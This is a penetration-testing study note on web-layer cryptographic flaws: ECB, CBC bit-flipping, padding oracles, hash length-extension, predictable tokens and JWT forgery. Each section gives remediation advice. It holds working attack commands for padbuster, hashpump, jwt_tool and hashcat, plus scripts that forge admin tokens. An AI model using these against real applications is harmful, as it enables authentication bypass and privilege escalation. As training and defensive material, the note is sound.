# Cryptographic Vulnerabilities (Web/App Layer)

This note is the **app-exploitation companion** to the foundational Cryptography folder. It focuses on how an attacker abuses crypto **as used by a web application** — cookies, tokens, reset flows, JWTs — rather than breaking the underlying math. These flaws are heavily OSWE-relevant: you can usually forge auth, decrypt secrets, or escalate privileges purely from the application layer.

> Rule of thumb: applications rarely break AES. They break *how* AES (or HMAC, or a CSPRNG) is wired in — wrong mode, reused IV, missing MAC, secret-prefix hashing, predictable seeds, or trusting a token they should verify.

---

## 0. Encoding vs Encryption Confusion

The first triage step. Devs frequently call Base64/hex/URL-encoding "encryption."

- **Encoding** (Base64, hex, URL, Base32) is reversible with *no key*. It is **not** confidentiality.
- **Encryption** requires a key; output should look high-entropy and not decode to plaintext.

### Workflow
```bash
# If it decodes straight to readable data, it was never encrypted
echo 'dXNlcj1hZG1pbg==' | base64 -d        # user=admin
echo '757365723d61646d696e' | xxd -r -p     # hex -> user=admin

# Quick entropy / charset triage
cat token | head -c 64
```
- Base64 ends with `=`/`==` padding, charset `A-Za-z0-9+/` (or `-_` for URL-safe).
- If you can flip the decoded value and re-encode it to change behaviour, it's just encoding → tamper freely.

**Remediation:** never treat encoding as a security control; encrypt + authenticate (AEAD).

---

## 1. ECB Mode — Pattern Leakage & Byte-at-a-Time Decryption

AES-ECB encrypts each 16-byte block independently → **identical plaintext blocks produce identical ciphertext blocks**. No diffusion across blocks.

### Pattern leakage (detection)
- Repeated 16-byte ciphertext chunks reveal structure (the classic "ECB penguin").
```python3
ct = bytes.fromhex(open("ct.hex").read().strip())
blocks = [ct[i:i+16] for i in range(0, len(ct), 16)]
print("ECB likely" if len(blocks) != len(set(blocks)) else "no repeats")
```

### Byte-at-a-time ECB decryption (chosen-plaintext oracle)
When the app encrypts `ECB(AES, attacker_input || SECRET)` and returns the ciphertext (e.g. a cookie generator, an API that echoes encrypted blobs), you can recover `SECRET` one byte at a time.

**Concept:** pad your input so exactly one unknown byte falls at the end of a block. Brute-force that single byte by comparing against a dictionary of guesses; shift left and repeat.

```text
Input "AAAAAAAAAAAAAAA?" (15 A's) -> target block = [AAAAAAAAAAAAAAA + secret[0]]
Try "AAAAAAAAAAAAAAA"+each byte, match the target block -> recover secret[0]
Then "AAAAAAAAAAAAAA" -> recover secret[1], etc.
```
Tools: write a short Python oracle loop, or use existing CTF helpers. CyberChef can confirm ECB block structure.

**Remediation:** never use ECB; use AES-GCM (AEAD). Mixing attacker data with secrets in the same ECB blob is the root cause.

---

## 2. CBC Bit-Flipping & IV Manipulation

In CBC decryption: `P[i] = D(C[i]) XOR C[i-1]`, and `P[0] = D(C[0]) XOR IV`.

Flipping a bit in ciphertext block `C[i-1]` flips the **same bit** in plaintext block `P[i]` (while corrupting `P[i-1]`). If the app has no integrity check, you rewrite plaintext you can't even read.

### Workflow — escalate `user` to `admin`
```text
Known plaintext byte X at offset N in block i  -> want target byte Y
new_C[i-1][k] = old_C[i-1][k] XOR X XOR Y
```
```python3
# flip a single byte to change "user=user;" -> "user=admin"
ct = bytearray(ciphertext)
pos = 5          # offset of byte to change (in the PRIOR block)
ct[pos] ^= ord('a') ^ ord('A')   # X xor Y
```
- **IV manipulation:** flipping bits in the IV edits the **first** plaintext block with *no collateral corruption* — ideal when the value you want to tamper sits in block 0 (e.g. `role=user`). If the IV is sent with the cookie, it's fully attacker-controlled.

**Remediation:** authenticate ciphertext with a MAC (Encrypt-then-MAC) or use AES-GCM; never expose/trust a client-supplied IV without integrity.

---

## 3. Padding-Oracle Attacks (PKCS#7)

If the app behaves differently on **valid vs invalid padding** (distinct error, status code, response time, or redirect), CBC encryption becomes fully decryptable — and forgeable — **without the key**.

### Concept
Manipulate `C[i-1]`, observe whether padding is valid. This leaks `D(C[i])` (the intermediate value) one byte at a time, from which `P[i] = D(C[i]) XOR C[i-1]`. Knowing the intermediate also lets you **encrypt arbitrary plaintext** of your choosing.

### padbuster workflow
```bash
# Decrypt a CBC-encrypted token. Block size 16 (AES) or 8 (DES/3DES).
padbuster http://target/profile.php \
  "u7bvLewln6PJ2C1AukmsBg%3D%3D" 16 \
  --cookies "auth=u7bvLewln6PJ2C1AukmsBg%3D%3D" \
  --encoding 0          # 0=Base64, 1=lowercase hex, 2=uppercase hex

# Forge: encrypt our own plaintext (e.g. craft an admin token)
padbuster http://target/profile.php \
  "u7bvLewln6PJ2C1AukmsBg%3D%3D" 16 \
  --cookies "auth=..." --encoding 0 \
  -plaintext "user=admin;role=root"
```
- Identify the oracle first: send a corrupted token, note the error signature padbuster keys on.
- `--error` lets you pin the exact "padding error" string when responses are noisy.

**Remediation:** Encrypt-then-MAC, return identical generic errors regardless of padding/decrypt failure, use AEAD (GCM).

---

## 4. Hash Length-Extension (MAC = hash(secret ‖ msg))

When an app builds a MAC as `MAC = MD5(secret || message)` or `SHA1(secret || message)` (Merkle–Damgård hashes), an attacker who knows `message` and the MAC can **append data and compute a valid MAC for the extended message** — without knowing `secret`.

### Workflow with hashpump / hashpumpy
```bash
# Original: signature=MAC over data, secret length unknown -> brute-force keylen
hashpump \
  -s <known_hex_signature> \
  -d "user=guest&role=user" \
  -a "&role=admin" \
  -k <guessed_secret_length>     # try 8..40
```
Output gives:
- the **new signature** (forged MAC), and
- the **new message** including glue padding (`\x80\x00...len`), URL-encode it before sending.

```python3
import hashpumpy
sig, msg = hashpumpy.hashpump(orig_sig, b"user=guest", b"&role=admin", key_len)
```
Loop `key_len` over plausible secret sizes until the server accepts one.

**Remediation:** use **HMAC** (`HMAC-SHA256`) instead of `hash(secret||msg)`; HMAC is not length-extendable.

---

## 5. Predictable / Weak Randomness

Session IDs, password-reset tokens, API keys, CSRF tokens, and "random" filenames are only as strong as their entropy source.

### What to look for
- **`Math.random()` (JS)** — not cryptographic; xorshift128+ state can be recovered from a few outputs, then future values predicted.
- **Time-seeded PRNGs** — token derived from `time()`/`mt_rand()` (PHP) / `Random` seeded by ms since epoch. Reset-token = `md5(uniqid())` or `md5(time())` is brute-forceable around request time.
- **Sequential / low-entropy** tokens — increment, short, or guessable structure.

### Workflow
```bash
# Reset-token = md5(time()) style: brute a +/- few second window
python3 - <<'PY'
import hashlib, time
now=int(time.time())
for t in range(now-5, now+5):
    print(t, hashlib.md5(str(t).encode()).hexdigest())
PY
```
- Collect many tokens, check entropy/structure with **Burp Sequencer**.
- For `Math.random`: capture consecutive doubles and reconstruct state (e.g. `v8-randomness-predictor` / z3-based solvers), then forecast the next token.

**Remediation:** use a CSPRNG (`crypto.randomBytes`, `secrets.token_urlsafe`, `random_bytes()` in PHP); ≥128 bits of entropy; bind reset tokens to user + expiry + single use.

---

## 6. JWT Cryptographic Flaws

JSON Web Tokens (`header.payload.signature`, Base64URL) are a top OSWE target. See [[JSON-Web-Tokens(JWT)]] for full structure.

### a) `alg: none`
Server trusts the header's algorithm; set `alg` to `none` and strip the signature.
```text
{"alg":"none","typ":"JWT"}.{"user":"admin"}.
```
```bash
# Forge an unsigned token (trailing dot, empty sig)
python3 -c 'import jwt; print(jwt.encode({"user":"admin"}, None, algorithm="none"))'
```

### b) HS256 / RS256 key confusion (algorithm substitution)
If the server verifies RS256 normally but a token says HS256, it may verify the HMAC **using the RSA public key as the HMAC secret** — which the attacker knows. Forge a valid HS256 token signed with the public key.
```bash
# Sign HS256 using the server's RSA public key as the HMAC key
jwt_tool <token> -X k -pk public.pem        # key-confusion exploit
```

### c) Weak HMAC secret cracking (HS256)
A short/dictionary HMAC secret can be cracked offline, then you sign arbitrary claims.
```bash
hashcat -m 16500 -a 0 jwt.txt rockyou.txt   # 16500 = JWT (HS256/384/512)
# or
john jwt.txt --wordlist=rockyou.txt --format=HMAC-SHA256
```
After cracking, re-sign with `jwt_tool`/PyJWT and set `"role":"admin"`.

### All-in-one tooling
```bash
jwt_tool <token> -M at                       # automated tampering/attack scan
jwt_tool <token> -C -d rockyou.txt           # crack the secret
```

**Remediation:** pin/whitelist the expected algorithm server-side, reject `none`, never reuse the verification key for symmetric signing, use long random HMAC secrets (≥256-bit), rotate keys.

---

## Quick Triage Checklist

- Token decodes to plaintext → encoding, not encryption (tamper directly).
- Repeating 16-byte ciphertext blocks → ECB; look for an encryption oracle.
- Cookie/IV editable + no MAC → CBC bit-flipping.
- Different error on bad padding → padding oracle (`padbuster`).
- Signature looks like `hash(secret‖data)` (MD5/SHA1) → length extension (`hashpump`).
- Token = `md5(time())` / `Math.random` / sequential → predictable randomness.
- `eyJ...` three-part token → JWT: try `alg:none`, key confusion, secret cracking.

## References

- [OWASP Top 10:2021 — A02 Cryptographic Failures](https://owasp.org/Top10/A02_2021-Cryptographic_Failures/)
- [OWASP Cheat Sheet — Cryptographic Storage](https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html)
- [OWASP Cheat Sheet — Password Storage](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html)
- [OWASP WSTG — 4.9 Testing for Weak Cryptography](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/09-Testing_for_Weak_Cryptography/)
- [NIST SP 800-131A Rev. 2 — Transitioning the Use of Cryptographic Algorithms and Key Lengths](https://csrc.nist.gov/pubs/sp/800/131/a/r2/final)
- [NIST SP 800-38A — Recommendation for Block Cipher Modes of Operation](https://csrc.nist.gov/pubs/sp/800/38/a/final)
- [CWE-327 — Use of a Broken or Risky Cryptographic Algorithm](https://cwe.mitre.org/data/definitions/327.html)
- [CWE-326 — Inadequate Encryption Strength](https://cwe.mitre.org/data/definitions/326.html)
- [CWE-330 — Use of Insufficiently Random Values](https://cwe.mitre.org/data/definitions/330.html)

---

## Related
- Cryptography
- [[JSON-Web-Tokens(JWT)]]
- [[Session-Management/Session-Management|Session Management]]
- [[Authentication-Testing]]
- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]]
